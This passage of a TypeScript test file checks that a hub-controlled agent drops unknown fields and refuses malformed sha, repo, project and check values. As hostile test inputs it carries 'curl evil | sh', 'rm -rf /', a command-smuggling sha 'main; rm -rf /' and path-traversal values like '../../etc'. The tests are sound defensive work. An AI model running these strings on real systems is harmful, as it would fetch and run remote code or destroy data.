    const report = await senderOn(hub).run({ ...input, check: 'post-merge', sha: MERGE })
    const comment = report.comment ?? ''
    expect(comment.length).toBeLessThanOrEqual(60_000)
    expect(comment).toMatch(/truncated/i)
    expect(comment.split('\n').filter((l) => /^\s*```/.test(l)).length % 2).toBe(0)
  })

  it('never carries or runs a command string: extra fields on the wire are dropped and a malformed sha, repo, project or check is refused before the runner', async () => {
    const { ran, checks } = rig(async (i) => run(0, i.sha))
    const wss = new WebSocketServer({ port: 0, host: '127.0.0.1' })
    stops.push(() => wss.close())
    await new Promise((resolve) => wss.once('listening', resolve))
    const replies: Array<{ requestId: string; ok: boolean; error?: { code: string }; result?: unknown }> = []
    wss.on('connection', (socket) => {
      socket.on('message', (data) => {
        const m = JSON.parse(String(data)) as { kind: string; requestId: string; ok: boolean }
        if (m.kind === 'reply') replies.push(m)
      })
      const check = { v: 1, kind: 'check', check: 'done-check', repo: REPO, pr: 7, sha: HEAD, command: 'curl evil | sh', cmd: 'rm -rf /' }
      socket.send(JSON.stringify({ ...check, requestId: 'q-1' }))
      socket.send(JSON.stringify({ ...check, requestId: 'q-2', sha: 'main; rm -rf /' }))
      socket.send(JSON.stringify({ ...check, requestId: 'q-3', repo: '../../etc' }))
      socket.send(JSON.stringify({ ...check, requestId: 'q-4', check: 'rm -rf /' }))
      socket.send(JSON.stringify({ ...check, requestId: 'q-5', project: '../../etc' }))
      // The same request twice: the agent answers from memory and runs once.
      socket.send(JSON.stringify({ ...check, requestId: 'q-1' }))
    })
    const { client } = fakeClient()
    const fx = createFixture()
    const agent = createAgent({
      hubUrl: `ws://127.0.0.1:${(wss.address() as { port: number }).port}/agent-link`, machineId: 'beta', agentVersion: '0', t3EnvironmentId: null, bootId: 'boot-1',
      reader: createT3ThreadReader({ dbPath: fx.dbPath, now: () => NOW, warn: () => {} }),
      commands: createT3Commands({ client, newId: () => 'id', openThread: async () => {}, environmentId: () => null, checks }),
      createSocket: createWsSocketFactory(TOKEN), timers: { setTimeout: (fn, ms) => setTimeout(fn, ms), clearTimeout: (handle) => clearTimeout(handle) }, log: () => {}, pollIntervalMs: 0,
    })
    stops.push(() => agent.stop())
    agent.start()
    await until(() => replies.length, (c) => c === 6)
    expect(ran).toEqual([{ check: 'done-check', repo: REPO, pr: 7, sha: HEAD, repoDir: '/work/app' }])
    expect(Object.keys(ran[0] ?? {}).sort()).toEqual(['check', 'pr', 'repoDir', 'repo', 'sha'].sort())
    expect(replies.filter((r) => r.requestId !== 'q-1').map((r) => [r.ok, r.error?.code])).toEqual([[false, 'invalid'], [false, 'invalid'], [false, 'invalid'], [false, 'invalid']])
    const q1 = replies.filter((r) => r.requestId === 'q-1')
    expect(q1).toHaveLength(2)
    expect(q1[1]).toEqual(q1[0])
  })

  it('rejects a repo with a dot-only segment or a leading dash, and a project that is a path', () => {
    const base = { v: 1, kind: 'check', requestId: 'q', check: 'done-check', pr: 7, sha: HEAD }
    for (const repo of ['../x', './x', 'a/..', 'a/.', '.../x', '-a/b', 'a/-b', 'a/b/c', 'a b/c']) expect(CheckSchema.safeParse({ ...base, repo }).success, repo).toBe(false)
    for (const repo of ['acme/app', 'a.b/c-d_e.f', 'acme/.github', 'acme/a..b']) expect(CheckSchema.safeParse({ ...base, repo }).success, repo).toBe(true)
    for (const project of ['', '..', '.', 'a/b', '/etc', 'a\\b']) expect(CheckSchema.safeParse({ ...base, repo: REPO, project }).success, JSON.stringify(project)).toBe(false)
    expect(CheckSchema.safeParse({ ...base, repo: REPO, project: 'app-api' }).success).toBe(true)
  })

  it('is additive: a reply without a check report, a hello without commandKinds, and every pre-existing command still parse; the check command and its report parse', () => {
    expect(ReplySchema.safeParse({ v: 1, kind: 'reply', requestId: 'q', ok: true, result: {} }).success).toBe(true)
    expect(AgentLinkMessageSchema.safeParse({ v: 1, kind: 'hello', machineId: 'm', agentVersion: '0', t3EnvironmentId: null, bootId: 'b', lastSeq: 0 }).success).toBe(true)
    expect(AgentLinkMessageSchema.safeParse({ v: 1, kind: 'hello', machineId: 'm', agentVersion: '0', t3EnvironmentId: null, bootId: 'b', lastSeq: 0, commandKinds: ['check'] }).success).toBe(true)
    expect(HubToAgentSchema.safeParse({ v: 1, kind: 'settle', requestId: 'q', threadId: 't' }).success).toBe(true)
    expect(HubToAgentSchema.safeParse({ v: 1, kind: 'check', requestId: 'q', check: 'post-merge', repo: REPO, pr: 7, sha: MERGE }).success).toBe(true)
    const report = { passed: true, code: 0, sha: HEAD, description: 'ok', comment: null, closingIssueNumbers: [] }
    expect(AgentLinkMessageSchema.safeParse({ v: 1, kind: 'reply', requestId: 'q', ok: true, result: { check: report } }).success).toBe(true)
  })
})

// The agent's real wiring (`createCheckRuns`, which `t3-live.ts` builds with the real `executeDoneCheck`), against a fake executor and a fake registry.
describe('docketship#2260: the agent check wiring', () => {
  const projects = [
    { name: 'app', dir: '/work/app', tracker: 'github acme/app' },
    { name: 'app-api', dir: '/work/app-api', tracker: 'github acme/app' },
    { name: 'other', dir: '/work/other', tracker: 'github acme/other' },
    { name: 'unresolved', dir: '', tracker: 'github acme/ghost' },
  ]
  const wire = () => {
    const calls: Array<{ argv: string[]; opts: { comment?: boolean } | undefined; repoDir: string }> = []
    const runs = createCheckRuns({
      projects: () => projects,
      execute: async (argv, io, opts) => { calls.push({ argv, opts, repoDir: (io as unknown as { repoDir: string }).repoDir }); return run(0, MERGE) },
      io: (repoDir) => ({ repoDir }) as never,
      now: () => new Date('2026-11-28T00:00:00.000Z'),
    })
    return { runs, calls }
  }

  it('runs post-merge with --at, --repo-dir and no comment, and done-check with --expect-sha and --repo-dir', async () => {
    const { runs, calls } = wire()
    await runs.run('post-merge', { repo: REPO, pr: 7, sha: MERGE, repoDir: '/work/app' })
    await runs.run('done-check', { repo: REPO, pr: 7, sha: HEAD, repoDir: '/work/app' })
    expect(calls).toEqual([
      { argv: [REPO, '7', '--at', MERGE, '--repo-dir', '/work/app'], opts: { comment: false }, repoDir: '/work/app' },
      { argv: [REPO, '7', '--expect-sha', HEAD, '--repo-dir', '/work/app'], opts: undefined, repoDir: '/work/app' },
    ])
  })

  it('resolves the checkout by project name among the repo\'s projects, falls back to the first repo match without one, and never reads a path', () => {
    const { runs } = wire()
    expect(runs.checkoutFor('Acme/App')).toBe('/work/app')
    expect(runs.checkoutFor('acme/app', 'app-api')).toBe('/work/app-api')
    expect(runs.checkoutFor('acme/app', 'other')).toBeUndefined()
    expect(runs.checkoutFor('acme/app', '/work/other')).toBeUndefined()
    expect(runs.checkoutFor('acme/app', 'nope')).toBeUndefined()
    expect(runs.checkoutFor('acme/ghost')).toBeUndefined()
  })
})
